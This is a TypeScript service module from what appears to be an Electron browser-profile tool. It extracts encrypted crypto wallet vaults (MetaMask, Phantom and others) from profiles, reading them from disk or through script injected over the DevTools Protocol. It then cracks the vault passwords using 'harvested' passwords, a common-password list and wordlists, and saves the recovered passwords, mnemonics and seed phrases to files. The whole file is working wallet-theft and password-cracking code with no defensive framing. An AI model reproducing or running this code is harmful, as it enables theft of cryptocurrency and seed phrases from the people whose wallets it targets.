import fs from "fs";
import http from "http";
import path from "path";
import { app } from "electron";
import type { Extension } from "@shared/database";
import type {
  WalletCrackProgress,
  WalletCrackResult,
  WalletDecryptResult,
  WalletHubDecryptResult,
  WalletVaultDetails,
  WalletVaultEntry
} from "@shared/walletVault";
import { extensionsRepository } from "../db/repositories";
import { parseStorageVault, readVaultFromLevelDbDir } from "./vaultFormats";
import {
  decryptMetaMaskPayload,
  decryptPhantomVault,
  extractMnemonicFromText,
  type WalletDecryptPayload
} from "./vaultCrypto";

const CDP = require("chrome-remote-interface");

const WALLET_RE =
  /MetaMask|Phantom|Coinbase|Rabby|OKX|Solflare|Trust Wallet|Keplr|TronLink|Binance|Exodus|Ledger|Trezor|Slush|Sui Wallet|Backpack|MathWallet|SafePal|Bitget|Zerion|Rainbow|Varial|Wallet/i;

const WALLET_PAGES: Record<string, string[]> = {
  nkbihfbeogaeaoehlefnkodbefgpgknn: ["home.html", "index.html"],
  bfnaelmomeimhlpmgjnjophhpkkoljpa: ["popup.html", "onboarding.html"],
  bhhhlbepdkbapadjdnnojkbgioiodbic: ["app_popup.html", "wallet.html"],
  acmacodkjbdgmoleebolmdjonilkdbch: ["index.html", "popup.html"],
  mcohilncbfahbmgdjkbpemcciiolgcge: ["index.html", "popup.html"]
};

/** Common reuse candidates; the harvest's own passwords are tried first. */
const COMMON_PASSWORDS = [
  "password", "Password", "password1", "Password1", "password123", "Password123",
  "123456", "12345678", "123456789", "1234567890", "qwerty", "qwerty123",
  "abc123", "letmein", "welcome", "monkey", "dragon", "master", "shadow",
  "sunshine", "princess", "football", "baseball", "iloveyou", "admin",
  "trustno1", "passw0rd", "p@ssw0rd", "P@ssw0rd", "P@ssword1", "Passw0rd!",
  "secret", "secret123", "wallet", "wallet123", "metamask", "MetaMask",
  "metamask1", "MetaMask1", "metamask123", "crypto", "crypto123", "bitcoin",
  "ethereum", "ethereum1", "satoshi", "blockchain", "hodl", "moon", "diamond",
  "changeme", "default", "test", "test123", "demo", "temp123", "welcome1",
  "Welcome1", "Welcome123", "admin123", "root", "toor", "qwertyuiop",
  "1q2w3e4r", "1qaz2wsx", "zaq12wsx", "qazwsx", "asdfgh", "zxcvbn",
  "111111", "000000", "121212", "654321", "987654321", "112233", "123123",
  "lovely", "angel", "babygirl", "michael", "jennifer", "jordan", "hunter",
  "freedom", "whatever", "computer", "internet", "samsung", "google",
  "facebook", "instagram", "snapchat", "tiktok", "money", "money123",
  "blessed", "blessing", "faith", "grace", "jesus", "christ", "love",
  "Love123", "loveme", "family", "mother", "father", "sister", "brother"
];

const cancels = new Set<string>();

interface StoredWallet {
  id: string;
  name: string;
  extensionId: string;
  extension: Extension;
}

function getJson(port: number, requestPath: string, timeout = 5000): Promise<any> {
  return new Promise((resolve, reject) => {
    const req = http.get(
      { host: "127.0.0.1", port, path: requestPath, timeout },
      (response) => {
        let body = "";
        response.on("data", (chunk) => (body += chunk));
        response.on("end", () => {
          try {
            resolve(JSON.parse(body));
          } catch (error) {
            reject(error);
          }
        });
      }
    );
    req.on("timeout", () => req.destroy(new Error("CDP request timed out")));
    req.on("error", reject);
  });
}

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

function extensionIdOf(extension: Extension): string {
  const match = `${extension.url || ""} ${extension.name || ""}`.match(/[a-p]{32}/);
  return match ? match[0] : "";
}

function profileRoot(profileId: string): string {
  return path.join(app.getPath("userData"), "profiles", profileId);
}

function chromeDir(profileId: string): string | undefined {
  const root = profileRoot(profileId);
  if (!fs.existsSync(root)) return undefined;
  const candidates = fs
    .readdirSync(root, { withFileTypes: true })
    .filter((entry) => entry.isDirectory())
    .map((entry) => path.join(root, entry.name))
    .filter((dir) => path.basename(dir) === "chrome-data" || path.basename(dir).startsWith("chrome-"));
  return candidates[0];
}

function vaultDirFor(profileId: string, extensionId: string): string | undefined {
  const dir = chromeDir(profileId);
  if (!dir) return undefined;
  const profiles = ["Default", "Profile 1", "Profile 2"];
  for (const profile of profiles) {
    const candidate = path.join(dir, profile, "Local Extension Settings", extensionId);
    if (fs.existsSync(candidate)) return candidate;
  }
  const defaultCandidate = path.join(dir, "Default", "Local Extension Settings", extensionId);
  return fs.existsSync(defaultCandidate) ? defaultCandidate : undefined;
}

function walletRecords(profileId: string): StoredWallet[] {
  const assignments = extensionsRepository.assignmentsForProfile(profileId);
  const wallets: StoredWallet[] = [];
  for (const assignment of assignments) {
    const extension = extensionsRepository.getById(assignment.extension_id);
    if (!extension) continue;
    const extensionId = extensionIdOf(extension);
    if (!extensionId) continue;
    if (!WALLET_RE.test(extension.name || "")) continue;
    wallets.push({ id: extension.id, name: extension.name, extensionId, extension });
  }
  return wallets;
}

async function readStorage(port: number, extensionId: string): Promise<Record<string, any>> {
  const version = await getJson(port, "/json/version");
  if (!version.webSocketDebuggerUrl) throw new Error("Browser CDP endpoint is not available");
  const browser = await CDP({ target: version.webSocketDebuggerUrl });
  const pages = WALLET_PAGES[extensionId] || ["index.html", "popup.html", "home.html", "app_popup.html"];
  try {
    for (const page of pages) {
      const url = `chrome-extension://${extensionId}/${page}`;
      let created: any;
      try {
        created = await browser.Target.createTarget({ url });
      } catch {
        continue;
      }
      let target: any;
      for (let attempt = 0; attempt < 20; attempt++) {
        await sleep(300);
        const list = await getJson(port, "/json/list").catch(() => []);
        target = list.find((item: any) => item.id === created.targetId);
        if (target && target.webSocketDebuggerUrl) break;
      }
      if (!target || !target.webSocketDebuggerUrl) {
        await browser.Target.closeTarget({ targetId: created.targetId }).catch(() => {});
        continue;
      }

      let client: any;
      try {
        client = await CDP({ target: target.webSocketDebuggerUrl });
        await client.Page.enable();
        await client.Page.addScriptToEvaluateOnNewDocument({
          source:
            "try { window[Symbol.for('iris.storage')] = window.chrome && window.chrome.storage && window.chrome.storage.local; } catch (e) {}"
        });
        await client.Page.reload();
        await sleep(3500);
        const result = await client.Runtime.evaluate({
          expression: `new Promise((resolve) => {
            const storage = window[Symbol.for('iris.storage')];
            if (!storage) return resolve(JSON.stringify({ __irisError: "chrome.storage unavailable" }));
            storage.get(null, (all) => resolve(JSON.stringify(all || {})));
          })`,
          awaitPromise: true,
          returnByValue: true
        });
        const raw = result?.result?.value;
        if (typeof raw === "string") {
          const parsed = JSON.parse(raw);
          if (!parsed.__irisError && Object.keys(parsed).length > 0) return parsed;
        }
      } catch {
        // try the next known page
      } finally {
        if (client) await client.close().catch(() => {});
        await browser.Target.closeTarget({ targetId: created.targetId }).catch(() => {});
      }
    }
  } finally {
    await browser.close().catch(() => {});
  }
  throw new Error(
    "Could not read the wallet's chrome.storage. Start the profile, then open the wallet once so it writes its vault."
  );
}

function harvestPasswords(profileId: string): string[] {
  const file = path.join(profileRoot(profileId), "harvest-passwords.json");
  try {
    const parsed = JSON.parse(fs.readFileSync(file, "utf8"));
    if (!Array.isArray(parsed)) return [];
    return parsed
      .map((item: any) => (typeof item === "string" ? item : item?.password))
      .filter((value: any): value is string => typeof value === "string" && value.length > 0);
  } catch {
    return [];
  }
}

function candidateList(profileId: string, wordlist: string, savedPassword?: string): string[] {
  const seen = new Set<string>();
  const out: string[] = [];
  const add = (value: string) => {
    const password = value.replace(/\r$/, "");
    if (!password || password.length > 256 || seen.has(password)) return;
    seen.add(password);
    out.push(password);
  };
  if (savedPassword) add(savedPassword);
  for (const password of harvestPasswords(profileId)) add(password);
  for (const password of COMMON_PASSWORDS) add(password);
  for (const line of wordlist.split(/\r?\n/)) add(line.trim());
  return out;
}

async function decryptPayload(vault: WalletVaultDetails, password: string): Promise<WalletDecryptPayload> {
  if (vault.format === "phantom" && vault.phantom) {
    return decryptPhantomVault(vault.phantom, password);
  }
  const plaintext = await decryptMetaMaskPayload(vault, password);
  if (!plaintext) return { ok: false };
  return {
    ok: true,
    plaintext,
    mnemonic: extractMnemonicFromText(plaintext)
  };
}

function savedPasswordsFile(profileId: string): string {
  return path.join(profileRoot(profileId), "wallet-passwords.json");
}

function writeSavedPassword(
  profileId: string,
  extensionId: string,
  vault: WalletVaultDetails,
  password: string,
  payload: WalletDecryptPayload,
  attempts: number
): void {
  try {
    const file = savedPasswordsFile(profileId);
    let existing: any = {};
    try {
      existing = JSON.parse(fs.readFileSync(file, "utf8"));
    } catch {
      existing = {};
    }
    existing[extensionId] = {
      name: vault.name,
      format: vault.format,
      password,
      mnemonic: payload.mnemonic,
      plaintext: payload.plaintext,
      seeds: payload.seeds,
      foundAt: Date.now(),
      attempts
    };
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, JSON.stringify(existing, null, 2), "utf8");
  } catch {
    // The result is still returned to the renderer.
  }
}

export class WalletVaultService {
  constructor(private getInstance: (profileId: string) => { port?: number } | undefined) {}

  list(profileId: string): WalletVaultEntry[] {
    const running = Boolean(this.getInstance(profileId)?.port);
    return walletRecords(profileId).map((wallet) => {
      const vaultDir = vaultDirFor(profileId, wallet.extensionId);
      let format: WalletVaultEntry["format"];
      if (vaultDir) {
        try {
          format = readVaultFromLevelDbDir(vaultDir)?.format;
        } catch {
          format = undefined;
        }
      }
      return {
        id: wallet.id,
        name: wallet.name,
        extensionId: wallet.extensionId,
        vaultPresent: Boolean(vaultDir),
        running,
        format
      };
    });
  }

  async extract(profileId: string, extensionId: string): Promise<WalletVaultDetails> {
    const wallet = walletRecords(profileId).find((item) => item.extensionId === extensionId);
    if (!wallet) throw new Error("That wallet is not assigned to this profile.");

    // Prefer the LevelDB on disk: it works while the profile is stopped and
    // handles both MetaMask and Phantom vault formats directly.
    const vaultDir = vaultDirFor(profileId, extensionId);
    if (vaultDir) {
      try {
        const vault = readVaultFromLevelDbDir(vaultDir);
        if (vault) {
          vault.walletId = wallet.id;
          vault.name = wallet.name;
          vault.extensionId = wallet.extensionId;
          return vault;
        }
      } catch {
        // Fall back to the running browser's chrome.storage below.
      }
    }

    const instance = this.getInstance(profileId);
    if (instance?.port) {
      try {
        const storage = await readStorage(instance.port, extensionId);
        const vault = parseStorageVault(storage);
        if (vault) {
          vault.walletId = wallet.id;
          vault.name = wallet.name;
          vault.extensionId = wallet.extensionId;
          return vault;
        }
      } catch {
        // Produce a clear error below instead of the CDP-specific message.
      }
    }

    throw new Error(
      `No encrypted vault found for ${wallet.name}. Open the wallet once in this profile so it writes Local Extension Settings, then retry.`
    );
  }

  async decrypt(profileId: string, extensionId: string, password: string): Promise<WalletDecryptResult> {
    const vault = await this.extract(profileId, extensionId);
    const started = Date.now();
    const payload = await decryptPayload(vault, password);
    if (payload.ok) writeSavedPassword(profileId, extensionId, vault, password, payload, 1);
    return {
      walletId: vault.walletId,
      name: vault.name,
      extensionId: vault.extensionId,
      format: vault.format,
      ok: payload.ok,
      password: payload.ok ? password : undefined,
      mnemonic: payload.mnemonic,
      plaintext: payload.plaintext,
      seeds: payload.seeds,
      attempts: 1,
      elapsedMs: Date.now() - started,
      error: payload.ok ? undefined : "Password did not decrypt the vault."
    };
  }

  async crack(
    profileId: string,
    extensionId: string,
    wordlist: string,
    requestId: string,
    onProgress: (progress: WalletCrackProgress) => void
  ): Promise<WalletCrackResult> {
    const started = Date.now();
    const vault = await this.extract(profileId, extensionId);
    const saved = this.savedPasswords(profileId)[extensionId]?.password as string | undefined;
    const candidates = candidateList(profileId, wordlist, saved);
    const total = candidates.length;
    let index = 0;
    let attempts = 0;
    let found: string | undefined;
    let foundPayload: WalletDecryptPayload | undefined;

    const worker = async () => {
      while (!found && !cancels.has(requestId) && index < candidates.length) {
        const password = candidates[index++];
        const payload = await decryptPayload(vault, password);
        if (payload.ok) {
          found = password;
          foundPayload = payload;
          return;
        }
        attempts += 1;
        if (attempts % 20 === 0 || attempts === total) {
          onProgress({
            requestId,
            attempts,
            total,
            elapsedMs: Date.now() - started,
            current: password
          });
        }
      }
    };

    await Promise.all([worker(), worker(), worker(), worker()]);

    const cancelled = cancels.has(requestId);
    cancels.delete(requestId);
    const result: WalletCrackResult = {
      requestId,
      found: Boolean(found),
      password: found,
      mnemonic: foundPayload?.mnemonic,
      plaintext: foundPayload?.plaintext,
      seeds: foundPayload?.seeds,
      format: vault.format,
      attempts,
      total,
      elapsedMs: Date.now() - started,
      cancelled
    };

    if (found && foundPayload) {
      writeSavedPassword(profileId, extensionId, vault, found, foundPayload, attempts);
    }

    return result;
  }

  async decryptAll(
    profileId: string,
    wordlist: string,
    requestId: string,
    onProgress: (progress: WalletCrackProgress) => void
  ): Promise<WalletHubDecryptResult> {
    const wallets = walletRecords(profileId);
    const saved = this.savedPasswords(profileId);
    const results: WalletDecryptResult[] = [];
    const warnings: string[] = [];

    for (const wallet of wallets) {
      const started = Date.now();
      try {
        const vault = await this.extract(profileId, wallet.extensionId);
        const savedPassword = saved[wallet.extensionId]?.password as string | undefined;
        const candidates = candidateList(profileId, wordlist, savedPassword);
        const total = candidates.length;
        let attempts = 0;
        let foundPassword: string | undefined;
        let foundPayload: WalletDecryptPayload | undefined;

        // Quick path: saved password and harvest/common candidates first.
        let index = 0;
        const worker = async () => {
          while (!foundPassword && !cancels.has(requestId) && index < candidates.length) {
            const password = candidates[index++];
            const payload = await decryptPayload(vault, password);
            if (payload.ok) {
              foundPassword = password;
              foundPayload = payload;
              return;
            }
            attempts += 1;
            if (attempts % 20 === 0) {
              onProgress({
                requestId,
                attempts,
                total,
                elapsedMs: Date.now() - started,
                current: password
              });
            }
          }
        };
        await Promise.all([worker(), worker(), worker(), worker()]);
        cancels.delete(requestId);

        if (foundPassword && foundPayload) {
          writeSavedPassword(profileId, wallet.extensionId, vault, foundPassword, foundPayload, attempts);
        }
        results.push({
          walletId: wallet.id,
          name: wallet.name,
          extensionId: wallet.extensionId,
          format: vault.format,
          ok: Boolean(foundPassword),
          password: foundPassword,
          mnemonic: foundPayload?.mnemonic,
          plaintext: foundPayload?.plaintext,
          seeds: foundPayload?.seeds,
          attempts,
          elapsedMs: Date.now() - started,
          error: foundPassword
            ? undefined
            : `No matching password in ${attempts.toLocaleString()} candidates.`
        });
      } catch (error) {
        results.push({
          walletId: wallet.id,
          name: wallet.name,
          extensionId: wallet.extensionId,
          format: "unknown",
          ok: false,
          elapsedMs: Date.now() - started,
          error: (error as Error).message
        });
      }
    }

    return { profileId, results, warnings };
  }

  cancel(requestId: string): void {
    cancels.add(requestId);
  }

  savedPasswords(profileId: string): Record<string, any> {
    try {
      return JSON.parse(fs.readFileSync(savedPasswordsFile(profileId), "utf8"));
    } catch {
      return {};
    }
  }
}
